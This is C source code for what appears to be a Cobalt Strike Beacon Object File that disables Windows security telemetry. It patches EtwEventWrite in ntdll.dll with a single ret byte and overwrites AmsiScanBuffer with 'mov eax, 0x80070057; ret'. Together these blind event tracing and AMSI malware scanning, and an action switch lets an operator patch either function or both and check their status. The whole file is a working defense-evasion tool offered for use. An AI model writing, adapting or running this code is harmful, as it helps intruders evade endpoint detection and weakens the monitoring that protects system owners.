#include <windows.h>
#include "beacon.h"

/* Dynamic Function Resolution */
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$GetModuleHandleA(LPCSTR);
DECLSPEC_IMPORT FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualProtect(LPVOID, SIZE_T, DWORD, PDWORD);
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR);

/*
 * Patch EtwEventWrite in ntdll.dll with a single ret (0xC3).
 * Returns TRUE on success.
 */
static BOOL patch_etw(void) {
    HMODULE hNtdll;
    FARPROC pEtwEventWrite;
    DWORD   oldProtect;

    hNtdll = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to get handle for ntdll.dll");
        return FALSE;
    }

    pEtwEventWrite = KERNEL32$GetProcAddress(hNtdll, "EtwEventWrite");
    if (!pEtwEventWrite) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to resolve EtwEventWrite");
        return FALSE;
    }

    if (!KERNEL32$VirtualProtect((LPVOID)pEtwEventWrite, 1, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualProtect (RWX) failed for EtwEventWrite");
        return FALSE;
    }

    /* Overwrite first byte with ret */
    *(unsigned char *)pEtwEventWrite = 0xC3;

    KERNEL32$VirtualProtect((LPVOID)pEtwEventWrite, 1, oldProtect, &oldProtect);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] EtwEventWrite patched (0xC3 ret)");
    return TRUE;
}

/*
 * Patch AmsiScanBuffer in amsi.dll so it returns E_INVALIDARG (0x80070057).
 * x64 patch: mov eax, 0x80070057 ; ret  =>  B8 57 00 07 80 C3
 * Returns TRUE on success.
 */
static BOOL patch_amsi(void) {
    HMODULE hAmsi;
    FARPROC pAmsiScanBuffer;
    DWORD   oldProtect;

    /* amsi.dll may not be loaded yet */
    hAmsi = KERNEL32$GetModuleHandleA("amsi.dll");
    if (!hAmsi) {
        hAmsi = KERNEL32$LoadLibraryA("amsi.dll");
        if (!hAmsi) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to load amsi.dll");
            return FALSE;
        }
    }

    pAmsiScanBuffer = KERNEL32$GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!pAmsiScanBuffer) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to resolve AmsiScanBuffer");
        return FALSE;
    }

    if (!KERNEL32$VirtualProtect((LPVOID)pAmsiScanBuffer, 6, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualProtect (RWX) failed for AmsiScanBuffer");
        return FALSE;
    }

    /* mov eax, 0x80070057 ; ret */
    unsigned char patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    unsigned char *dst = (unsigned char *)pAmsiScanBuffer;
    int i;
    for (i = 0; i < 6; i++) {
        dst[i] = patch[i];
    }

    KERNEL32$VirtualProtect((LPVOID)pAmsiScanBuffer, 6, oldProtect, &oldProtect);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] AmsiScanBuffer patched (mov eax, 0x80070057; ret)");
    return TRUE;
}

/*
 * Check whether EtwEventWrite and AmsiScanBuffer appear to be patched
 * by inspecting their first byte(s).
 */
static void check_status(void) {
    HMODULE hNtdll;
    FARPROC pEtwEventWrite;
    HMODULE hAmsi;
    FARPROC pAmsiScanBuffer;

    /* --- ETW --- */
    hNtdll = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        pEtwEventWrite = KERNEL32$GetProcAddress(hNtdll, "EtwEventWrite");
        if (pEtwEventWrite) {
            unsigned char first = *(unsigned char *)pEtwEventWrite;
            if (first == 0xC3) {
                BeaconPrintf(CALLBACK_OUTPUT, "[*] EtwEventWrite: PATCHED (first byte = 0xC3)");
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[*] EtwEventWrite: NOT patched (first byte = 0x%02X)", first);
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[-] Could not resolve EtwEventWrite");
        }
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Could not get ntdll.dll handle");
    }

    /* --- AMSI --- */
    hAmsi = KERNEL32$GetModuleHandleA("amsi.dll");
    if (hAmsi) {
        pAmsiScanBuffer = KERNEL32$GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (pAmsiScanBuffer) {
            unsigned char first = *(unsigned char *)pAmsiScanBuffer;
            if (first == 0xB8) {
                BeaconPrintf(CALLBACK_OUTPUT, "[*] AmsiScanBuffer: PATCHED (first byte = 0xB8)");
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[*] AmsiScanBuffer: NOT patched (first byte = 0x%02X)", first);
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[-] Could not resolve AmsiScanBuffer");
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] amsi.dll not loaded in current process");
    }
}

void go(char *args, int len) {
    datap parser;
    int   action;

    BeaconDataParse(&parser, args, len);
    action = BeaconDataInt(&parser);

    switch (action) {
        case 0: /* Patch ETW only */
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Patching ETW (EtwEventWrite)...");
            patch_etw();
            break;

        case 1: /* Patch AMSI only */
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Patching AMSI (AmsiScanBuffer)...");
            patch_amsi();
            break;

        case 2: /* Patch both */
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Patching ETW and AMSI...");
            patch_etw();
            patch_amsi();
            break;

        case 3: /* Check status */
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Checking patch status...");
            check_status();
            break;

        default:
            BeaconPrintf(CALLBACK_ERROR,
                "[-] Invalid action: %d. Use 0=ETW, 1=AMSI, 2=both, 3=check status", action);
            break;
    }
}
